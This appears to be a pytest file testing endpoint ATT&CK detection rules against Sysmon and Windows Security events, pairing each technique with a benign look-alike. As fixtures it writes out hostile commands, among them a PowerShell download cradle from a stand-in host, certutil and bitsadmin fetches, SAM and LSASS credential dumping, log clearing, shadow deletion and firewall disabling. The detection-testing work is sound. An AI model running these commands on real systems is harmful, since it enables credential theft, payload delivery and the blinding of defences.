"""
Endpoint ATT&CK rules (backend/app/modules/correlation/mitre_endpoint.py, table endpoint-attack-v4).

Every rule has at least one positive case (the technique's canonical form) and one benign look-alike that must NOT fire, because a rule that fires on everything
proves nothing. The cases use public technique definitions and invented hosts and paths, not captured data. Typed-field rules are driven through the real
normaliser with Sysmon and Windows Security records, so the whitelisted ``source_fields`` path is exercised end to end.
"""

from __future__ import annotations

import pytest

from app.modules.correlation.mitre_endpoint import ENDPOINT_MAPPING_VERSION, ENDPOINT_RULES, map_endpoint_techniques
from app.modules.correlation.normalize import normalize_records


def _sysmon(event_id: str, i: int, **fields):
    return {"SourceName": "Microsoft-Windows-Sysmon", "Channel": "Microsoft-Windows-Sysmon/Operational", "Hostname": "ws1", "EventID": str(event_id),
            "UtcTime": f"2026-01-02 03:04:{i % 60:02d}.000", "ProcessGuid": "{00000000-0000-0000-0000-00000000%04d}" % i, **fields}


def _proc(i: int, image: str, cmd: str, parent: str = "C:\\Windows\\explorer.exe"):
    return _sysmon("1", i, Image=image, CommandLine=cmd, ParentImage=parent, ProcessId=str(100 + i), User="LAB\\u")


def _techniques(records):
    norm = normalize_records(records)
    assert not norm.rejected, norm.rejected
    return {m.technique_id for m in map_endpoint_techniques(norm.events)}


SYS = "C:\\Windows\\System32\\"
COMMAND_CASES = [
    # (image, command line that must fire, technique, benign look-alike that must not fire the same technique)
    (SYS + "reg.exe", "reg save HKLM\\sam C:\\t\\sam.save", "T1003.002", "reg export HKLM\\SYSTEM\\CurrentControlSet\\Services\\Foo C:\\t\\foo.reg"),
    (SYS + "ntdsutil.exe", "ntdsutil \"ac i ntds\" ifm \"create full c:\\t\"", "T1003.003", "ntdsutil \"metadata cleanup\" quit"),
    (SYS + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell -nop -c IEX (New-Object Net.WebClient).DownloadString('http://x.test/a')", "T1059.001",
     "powershell -File C:\\scripts\\inventory.ps1"),
    (SYS + "mshta.exe", "mshta vbscript:Execute(\"x\")", "T1218.005", "mshta"),
    (SYS + "regsvr32.exe", "regsvr32 /s /n /u /i:http://x.test/a.sct scrobj.dll", "T1218.010", "regsvr32 /s C:\\app\\component.dll"),
    (SYS + "rundll32.exe", "rundll32 javascript:\"\\..\\mshtml,RunHTMLApplication \"", "T1218.011", "rundll32 user32.dll,LockWorkStation"),
    (SYS + "control.exe", "control C:\\ProgramData\\evil.cpl", "T1218.002", "control sysdm.cpl"),
    ("C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe", "InstallUtil.exe /logfile= /LogToConsole=false /u C:\\p\\a.dll", "T1218.004", "InstallUtil.exe"),
    ("C:\\Windows\\hh.exe", "hh.exe C:\\ProgramData\\a.chm", "T1218.001", "hh.exe"),
    (SYS + "msiexec.exe", "msiexec /q /i http://x.test/a.msi", "T1218.007", "msiexec /i C:\\setup\\app.msi"),
    (SYS + "cmstp.exe", "cmstp.exe /s /ni C:\\a.inf", "T1218.003", "cmstp.exe"),
    (SYS + "wbem\\wmic.exe", "wmic /node:HOST2 process call create calc.exe", "T1047", "wmic os get caption"),
    (SYS + "wbem\\wmic.exe", "wmic process list /FORMAT:\"https://x.test/a.xsl\"", "T1220", "wmic process list brief"),
    (SYS + "schtasks.exe", "schtasks /create /tn Updater /tr C:\\a.exe /sc daily", "T1053.005", "schtasks /query"),
    (SYS + "sc.exe", "sc config Fax binPath= \"C:\\a.exe\"", "T1543.003", "sc query Fax"),
    (SYS + "reg.exe", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v U /d C:\\a.exe", "T1547.001", "reg add HKCU\\Software\\Vendor /v A /d 1"),
    (SYS + "reg.exe", "REG ADD HKCU\\Environment /v UserInitMprLogonScript /t REG_SZ /d C:\\a.bat", "T1037.001", "reg add HKCU\\Environment /v TEMP /d C:\\t"),
    (SYS + "reg.exe", "reg add HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command /d C:\\a.exe", "T1548.002", "reg add HKCU\\Software\\Classes\\.txt /d txtfile"),
    (SYS + "auditpol.exe", "auditpol /set /category:\"Logon/Logoff\" /success:disable", "T1562.002", "auditpol /get /category:*"),
    (SYS + "wevtutil.exe", "wevtutil cl Security", "T1070.001", "wevtutil qe System /c:5"),
    (SYS + "vssadmin.exe", "vssadmin delete shadows /all /quiet", "T1490", "vssadmin list shadows"),
    (SYS + "net.exe", "net use \\\\10.0.0.5\\C$ /user:a b", "T1021.002", "net use Z: \\\\fileserver\\public"),
    (SYS + "reg.exe", "reg query \"HKLM\\Software\\Microsoft\\Internet Explorer\" /v svcVersion", "T1518", "reg add HKCU\\Software\\X /v a /d 1"),
    (SYS + "net.exe", "net localgroup administrators", "T1069.001", "net localgroup administrators bob /add"),
    (SYS + "net.exe", "net group \"Domain Admins\" /domain", "T1069.002", "net group Finance"),
    (SYS + "net.exe", "net user /domain", "T1087.002", "net user bob /add"),
    (SYS + "net.exe", "net user hacker P@ss1 /add", "T1136.001", "net user /domain"),
    (SYS + "certutil.exe", "certutil -urlcache -split -f http://x.test/a a.exe", "T1105", "certutil -store my"),
    (SYS + "certutil.exe", "certutil -decode a.b64 a.exe", "T1140", "certutil -hashfile a.exe SHA256"),
    (SYS + "bitsadmin.exe", "bitsadmin /transfer j http://x.test/a C:\\a", "T1197", "bitsadmin /list"),
]


@pytest.mark.parametrize("image,cmd,technique,benign", COMMAND_CASES, ids=[c[2] + ":" + c[1][:18] for c in COMMAND_CASES])
def test_command_rule_fires_on_the_canonical_form_and_not_on_the_look_alike(image, cmd, technique, benign):
    assert technique in _techniques([_proc(1, image, cmd)])
    benign_image = image
    assert technique not in _techniques([_proc(2, benign_image, benign)])


def test_a_registry_subkey_export_is_not_a_hive_dump():
    """Found on the dev half of the public captures: exporting a key under SYSTEM was mistaken for saving the SYSTEM hive."""
    assert "T1003.002" not in _techniques([_proc(1, SYS + "reg.exe", "reg export \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Winlogon\\Notifications\" n.reg /y")])
    assert "T1003.002" in _techniques([_proc(1, SYS + "reg.exe", "reg save HKLM\\SYSTEM system.save")])


def _access(i, source, target, mask):
    return _sysmon("10", i, SourceImage=source, TargetImage=target, GrantedAccess=mask, SourceProcessId="9", TargetProcessId="8")


LSASS = "C:\\Windows\\system32\\lsass.exe"


def test_lsass_read_fires_for_a_user_path_process_with_the_read_right():
    assert "T1003.001" in _techniques([_access(1, "C:\\Users\\u\\Desktop\\tool.exe", LSASS, "0x1fffff")])
    assert "T1003.001" in _techniques([_access(1, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", LSASS, "0x1010")])


def test_lsass_read_ignores_os_components_the_read_right_missing_and_other_targets():
    assert "T1003.001" not in _techniques([_access(1, "C:\\Windows\\System32\\wininit.exe", LSASS, "0x1fffff")])
    assert "T1003.001" not in _techniques([_access(1, "C:\\Windows\\System32\\svchost.exe", LSASS, "0x1410")])
    assert "T1003.001" not in _techniques([_access(1, "C:\\Users\\u\\tool.exe", LSASS, "0x1400")])          # query right only
    assert "T1003.001" not in _techniques([_access(1, "C:\\Users\\u\\tool.exe", "C:\\Windows\\notepad.exe", "0x1fffff")])


def test_a_masquerading_name_outside_an_os_directory_is_not_allow_listed():
    assert "T1003.001" in _techniques([_access(1, "C:\\Users\\u\\csrss.exe", LSASS, "0x1fffff")])


def test_remote_thread_ignores_csrss_and_flags_others():
    assert "T1055" in _techniques([_sysmon("8", 1, SourceImage="C:\\Users\\u\\a.exe", TargetImage="C:\\Windows\\notepad.exe")])
    assert "T1055" not in _techniques([_sysmon("8", 1, SourceImage="C:\\Windows\\System32\\csrss.exe", TargetImage="C:\\Windows\\notepad.exe")])


def test_run_key_value_by_a_script_host_fires_and_by_defender_does_not():
    key = "HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"
    assert "T1547.001" in _techniques([_sysmon("13", 1, Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", TargetObject=key, EventType="SetValue", Details="x")])
    assert "T1547.001" not in _techniques([_sysmon("13", 1, Image="C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe", TargetObject=key, EventType="SetValue", Details="x")])
    assert "T1547.001" not in _techniques([_sysmon("13", 1, Image="C:\\x\\a.exe", TargetObject="HKU\\S-1\\Software\\Vendor\\Run2", EventType="SetValue", Details="x")])


def test_startup_folder_script_fires_and_a_shortcut_does_not():
    base = "C:\\Users\\u\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"
    assert "T1547.001" in _techniques([_sysmon("11", 1, Image="C:\\x\\a.exe", TargetFilename=base + "a.hta")])
    assert "T1547.001" not in _techniques([_sysmon("11", 1, Image="C:\\x\\a.exe", TargetFilename=base + "a.lnk")])


def test_uac_hijack_registry_value_fires():
    key = "HKU\\S-1\\Software\\Classes\\ms-settings\\Shell\\Open\\command\\(Default)"
    assert "T1548.002" in _techniques([_sysmon("13", 1, Image="C:\\x\\a.exe", TargetObject=key, EventType="SetValue", Details="x")])


def test_wmi_provider_spawn_and_winrm_host_process():
    assert "T1047" in _techniques([_proc(1, SYS + "cmd.exe", "cmd /c whoami", parent="C:\\Windows\\System32\\wbem\\WmiPrvSE.exe")])
    assert "T1047" not in _techniques([_proc(1, SYS + "cmd.exe", "cmd /c whoami", parent="C:\\Windows\\explorer.exe")])
    assert "T1021.006" in _techniques([_proc(1, SYS + "wsmprovhost.exe", "C:\\Windows\\system32\\wsmprovhost.exe -Embedding")])


def _security(event_id: str, i: int, **fields):
    return {"SourceName": "Microsoft-Windows-Security-Auditing", "Channel": "Security", "Hostname": "ws1", "EventID": event_id,
            "TimeCreated": f"2026-01-02T03:04:{i % 60:02d}.000Z", **fields}


def test_security_events_4719_and_1102():
    assert "T1562.002" in _techniques([_security("4719", 1, SubjectUserName="admin", AuditPolicyChanges="%%8448")])
    assert "T1070.001" in _techniques([_security("1102", 2, SubjectUserName="admin")])
    assert _techniques([_security("4624", 3, TargetUserName="u", LogonType="2")]) == set()


def test_process_creation_through_windows_security_4688_is_read_too():
    rec = _security("4688", 1, NewProcessName=SYS + "schtasks.exe", CommandLine="schtasks /create /tn x /tr C:\\a.exe", SubjectUserName="u", NewProcessId="0x10")
    assert "T1053.005" in _techniques([rec])


def test_source_fields_are_bounded_whitelisted_and_never_an_entity():
    long_value = "A" * 900
    norm = normalize_records([_sysmon("10", 1, SourceImage="C:\\x\\a.exe", TargetImage=long_value, GrantedAccess="0x10", Secret="do-not-copy", Hashes="SHA256=" + "a" * 64)])
    event = norm.events[0]
    fields = dict(event.source_fields)
    assert len(fields["TargetImage"]) == 300 and "Secret" not in fields and "Hashes" not in fields
    assert all(value not in {v for _, v in event.entities} for value in fields.values())


def test_table_integrity():
    ids = [r.rule_id for r in ENDPOINT_RULES]
    assert len(ids) == len(set(ids))
    assert ENDPOINT_MAPPING_VERSION == "endpoint-attack-v4"
    assert all(r.limitation and r.tactics and r.technique_name for r in ENDPOINT_RULES)
    assert all(r.rule_id.startswith("EP-") for r in ENDPOINT_RULES)


def test_duplicate_records_are_one_piece_of_evidence():
    rec = _proc(1, SYS + "schtasks.exe", "schtasks /create /tn x /tr C:\\a.exe")
    norm = normalize_records([rec, dict(rec), dict(rec)])
    mapped = [m for m in map_endpoint_techniques(norm.events) if m.technique_id == "T1053.005"]
    assert len(mapped) == 1 and mapped[0].independent_evidence_count == 1


WORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"


@pytest.mark.parametrize("parent,image", [
    (WORD, SYS + "cmd.exe"),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", SYS + "WindowsPowerShell\\v1.0\\powershell.exe"),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", SYS + "mshta.exe"),
])
def test_office_program_starting_an_interpreter_maps_to_user_execution(parent, image):
    assert "T1204.002" in _techniques([_proc(1, image, "x", parent=parent)])


@pytest.mark.parametrize("parent,image", [
    (WORD, SYS + "splwow64.exe"),                                   # Office print helper, not an interpreter
    ("C:\\Windows\\explorer.exe", SYS + "cmd.exe"),                 # the user started the shell
    ("C:\\Tools\\notwinword.exe", SYS + "cmd.exe"),                 # a name that only ends like Word
    ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", SYS + "cmd.exe"),  # browsers are excluded (ADR-019)
])
def test_office_rule_ignores_look_alikes_and_browsers(parent, image):
    assert "T1204.002" not in _techniques([_proc(1, image, "x", parent=parent)])


def test_office_rule_needs_sysmon_lineage_not_4688():
    rec = _security("4688", 1, NewProcessName=SYS + "cmd.exe", ParentProcessName=WORD, CommandLine="cmd /c x", SubjectUserName="u", NewProcessId="0x10")
    assert "T1204.002" not in _techniques([rec])


def test_wevtutil_clear_fires_on_the_subcommand_not_on_a_file_name_or_an_export():
    assert "T1070.001" in _techniques([_proc(1, SYS + "wevtutil.exe", "wevtutil.exe cl Security")])
    assert "T1070.001" in _techniques([_proc(2, SYS + "wevtutil.exe", "\"C:\\Windows\\System32\\wevtutil.exe\" clear-log \"Windows PowerShell\"")])
    assert "T1070.001" in _techniques([_proc(3, SYS + "wevtutil.exe", "wevtutil /r:HOST2 cl System")])
    assert "T1070.001" not in _techniques([_proc(4, SYS + "wevtutil.exe", "wevtutil epl Security C:\\bak\\cl.evtx")])


# ---- endpoint-attack-v4 (2026-12-07): each added rule has a canonical positive and benign look-alikes that must not fire.

V4_COMMAND_CASES = [
    # (image, command line that must fire, technique, benign look-alikes that must not fire the same technique)
    (SYS + "cmd.exe", "cmd.exe /c certutil -urlcache -split -f http://x.test/a.exe C:\\ProgramData\\a.exe", "T1105",
     ("cmd.exe /c certutil -hashfile C:\\a.exe SHA256", "cmd.exe /c echo urlcache certutil")),
    (SYS + "cmd.exe", "cmd /c copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\System32\\config\\SAM C:\\t\\s", "T1003.002",
     ("cmd /c dir \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Users", "cmd /c copy C:\\Windows\\System32\\config\\systemprofile\\a.txt C:\\t")),
    (SYS + "esentutl.exe", "esentutl.exe /y /vss C:\\Windows/System32/config/SAM /d C:\\t\\sam", "T1003.002",
     ("esentutl.exe /y C:\\data\\mail.edb /d C:\\backup\\mail.edb", "esentutl.exe /mh C:\\Windows\\System32\\config\\SAM")),
    (SYS + "netsh.exe", "netsh advfirewall firewall add rule name=x dir=in action=allow protocol=TCP localport=4444", "T1562.004",
     ("netsh advfirewall firewall show rule name=all", "netsh interface ip show config")),
    (SYS + "netsh.exe", "netsh advfirewall set allprofiles state off", "T1562.004", ("netsh advfirewall set allprofiles state on",)),
    (SYS + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell Set-NetFirewallProfile -Profile Domain -Enabled False", "T1562.004",
     ("powershell Get-NetFirewallProfile", "powershell Set-NetFirewallProfile -Profile Domain -Enabled True")),
    (SYS + "reg.exe", "reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\MiniNt", "T1562.002", ("reg query HKLM\\SYSTEM\\CurrentControlSet\\Control\\MiniNt",)),
    (SYS + "reg.exe", "reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\EventLog\\Security /v File /t REG_EXPAND_SZ /d C:\\t\\x.evtx /f", "T1562.002",
     ("reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\EventLog\\Security /v MaxSize /t REG_DWORD /d 4194304 /f",)),
    (SYS + "reg.exe", "reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\EventLog /v Start /t REG_DWORD /d 4 /f", "T1562.002",
     ("reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\EventLog /v Start /t REG_DWORD /d 2 /f",)),
    (SYS + "net.exe", "net view \\\\fileserver /all", "T1135",
     ("net share data=C:\\data /grant:everyone,read", "net share data /delete", "net use Z: \\\\fileserver\\public")),
    (SYS + "net.exe", "net share", "T1135", ("net user /domain",)),
]


@pytest.mark.parametrize("image,cmd,technique,benign", V4_COMMAND_CASES, ids=[c[2] + ":" + c[1][:18] for c in V4_COMMAND_CASES])
def test_v4_command_rule_fires_on_the_canonical_form_and_not_on_look_alikes(image, cmd, technique, benign):
    assert technique in _techniques([_proc(1, image, cmd)])
    for i, line in enumerate(benign, start=2):
        assert technique not in _techniques([_proc(i, image, line)]), line


def test_lsass_dump_file_fires_and_wer_or_other_dumps_do_not():
    tm = SYS + "Taskmgr.exe"
    assert "T1003.001" in _techniques([_sysmon("11", 1, Image=tm, TargetFilename="C:\\Users\\u\\AppData\\Local\\Temp\\lsass.DMP")])
    assert "T1003.001" in _techniques([_sysmon("11", 2, Image="C:\\x\\a.exe", TargetFilename="C:\\t\\lsass_1234.dmp")])
    assert "T1003.001" not in _techniques([_sysmon("11", 3, Image=SYS + "WerFault.exe", TargetFilename="C:\\ProgramData\\Microsoft\\Windows\\WER\\lsass.exe.640.dmp")])
    assert "T1003.001" not in _techniques([_sysmon("11", 4, Image=tm, TargetFilename="C:\\Users\\u\\AppData\\Local\\Temp\\notepad.DMP")])
    assert "T1003.001" not in _techniques([_sysmon("11", 5, Image=tm, TargetFilename="C:\\t\\lsass.txt")])


REPL_ALL = "%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2} {19195a5b-6da0-11d0-afd3-00c04fd930c9}"


def test_dcsync_fires_for_a_user_account_and_not_for_a_domain_controller_or_other_rights():
    assert "T1003.006" in _techniques([_security("4662", 1, SubjectUserName="bob", Properties=REPL_ALL)])
    assert "T1003.006" not in _techniques([_security("4662", 2, SubjectUserName="DC2$", Properties=REPL_ALL)])
    assert "T1003.006" not in _techniques([_security("4662", 3, SubjectUserName="bob", Properties="%%7684 {bf967aba-0de6-11d0-a285-00aa003049e2}")])
    assert "T1003.006" not in _techniques([_security("4663", 4, SubjectUserName="bob", Properties=REPL_ALL)])


def test_core_process_name_outside_windows_is_masquerading_and_the_real_one_is_not():
    fake = "C:\\Users\\u\\AppData\\Roaming\\Microsoft\\svchost.exe"
    assert "T1036.005" in _techniques([_proc(1, fake, fake + " -listen 4444")])
    assert "T1036.005" in _techniques([_proc(2, fake, "\"" + fake + "\"")])
    assert "T1036.005" in _techniques([_security("4688", 3, NewProcessName=fake, CommandLine="svchost.exe", SubjectUserName="u", NewProcessId="0x10")])
    assert "T1036.005" not in _techniques([_proc(4, SYS + "svchost.exe", "C:\\Windows\\system32\\svchost.exe -k netsvcs -p")])
    assert "T1036.005" not in _techniques([_proc(5, SYS + "svchost.exe", "svchost.exe -k netsvcs")])                  # bare name: path not known
    assert "T1036.005" not in _techniques([_proc(6, "D:\\Windows\\System32\\svchost.exe", "D:\\Windows\\System32\\svchost.exe -k x")])
    assert "T1036.005" not in _techniques([_proc(7, "C:\\Tools\\mysvchost.exe", "C:\\Tools\\mysvchost.exe")])           # a different name


def test_scheduled_task_events_by_a_user_fire_and_windows_own_task_maintenance_does_not():
    assert "T1053.005" in _techniques([_security("4698", 1, SubjectUserName="bob", TaskName="\\Updater")])
    assert "T1053.005" in _techniques([_security("4702", 2, SubjectUserName="bob", TaskName="\\Microsoft\\Windows\\X\\Y")])
    assert "T1053.005" not in _techniques([_security("4702", 3, SubjectUserName="WS1$", TaskName="\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan")])
    assert "T1053.005" not in _techniques([_security("4699", 4, SubjectUserName="bob", TaskName="\\Updater")])     # task deleted is not creation


def test_eventlog_registry_events():
    base = "HKLM\\System\\CurrentControlSet\\"
    assert "T1562.002" in _techniques([_sysmon("12", 1, Image="C:\\x\\a.exe", TargetObject=base + "Control\\MiniNt", EventType="CreateKey")])
    assert "T1562.002" not in _techniques([_sysmon("12", 2, Image="C:\\x\\a.exe", TargetObject=base + "Control\\MiniNt", EventType="DeleteKey")])
    assert "T1562.002" in _techniques([_sysmon("13", 3, Image="C:\\x\\a.exe", TargetObject=base + "Services\\EventLog\\Start", EventType="SetValue", Details="DWORD (0x00000004)")])
    assert "T1562.002" not in _techniques([_sysmon("13", 4, Image="C:\\x\\a.exe", TargetObject=base + "Services\\EventLog\\Start", EventType="SetValue", Details="DWORD (0x00000002)")])
    assert "T1562.002" in _techniques([_sysmon("13", 5, Image="C:\\x\\a.exe", TargetObject=base + "Services\\EventLog\\Security\\File", EventType="SetValue", Details="C:\\t\\x.evtx")])
    assert "T1562.002" not in _techniques([_sysmon("13", 6, Image="C:\\x\\a.exe", TargetObject=base + "Services\\EventLog\\Security\\MaxSize", EventType="SetValue", Details="DWORD (0x01000000)")])
    assert "T1562.002" not in _techniques([_sysmon("13", 7, Image="C:\\x\\a.exe", TargetObject=base + "Services\\MyService\\File", EventType="SetValue", Details="x")])


IIS = "C:\\Windows\\System32\\inetsrv\\w3wp.exe"


def test_web_server_worker_starting_a_shell_is_a_web_shell_and_other_children_are_not():
    assert "T1505.003" in _techniques([_proc(1, SYS + "cmd.exe", "cmd /c whoami", parent=IIS)])
    assert "T1505.003" in _techniques([_proc(2, SYS + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell -c x",
                                             parent="C:\\Program Files\\Microsoft\\Exchange Server\\V15\\Bin\\UMWorkerProcess.exe")])
    assert "T1505.003" not in _techniques([_proc(3, SYS + "csc.exe", "csc.exe /noconfig", parent=IIS)])            # ASP.NET compiling a page
    assert "T1505.003" not in _techniques([_proc(4, SYS + "cmd.exe", "cmd /c x", parent="C:\\Tools\\notw3wp.exe")])
    assert "T1505.003" not in _techniques([_security("4688", 5, NewProcessName=SYS + "cmd.exe", ParentProcessName=IIS, CommandLine="cmd /c x",
                                                     SubjectUserName="u", NewProcessId="0x10")])


def test_every_rule_stays_fast_on_a_hostile_command_line():
    # Evidence text is attacker-controlled. A crafted command line must not make a rule backtrack: the first v4 event-log rule
    # (one expression with several ".*") took over 10 s, and the certutil and esentutl forms 0.2-0.4 s, on inputs like these. Inputs are longer than the 500-character
    # normaliser cap on purpose, so the rules do not depend on that cap.
    import time

    from app.modules.correlation.models import CorrelationEvent

    sl = chr(92)
    units = ["add " + sl + "services" + sl + "eventlog" + sl + "x /v ", sl + "services" + sl + "eventlog /v start /d ",
             "certutil ", "/y ", sl + "config" + sl, "add ", "share ", "firewall ", "-enabled "]
    names = ("reg.exe", "cmd.exe", "esentutl.exe", "net.exe", "netsh.exe", "powershell.exe", "certutil.exe", "sc.exe")
    worst = 0.0
    for unit in units:
        cmd = "add " + unit * (10000 // len(unit))
        events = [CorrelationEvent.model_construct(process_name=n, command_line=cmd, source_type="sysmon", source_event_id="1",
                                                   source_fields=(), user=None) for n in names]
        for rule in ENDPOINT_RULES:
            t = time.perf_counter()
            try:
                rule.match(events)
            except Exception:
                pass  # matchers that need fields model_construct does not set are not the subject here
            worst = max(worst, time.perf_counter() - t)
    assert worst < 0.15, f"slowest rule took {worst:.3f} s on a 10,000-character command line"
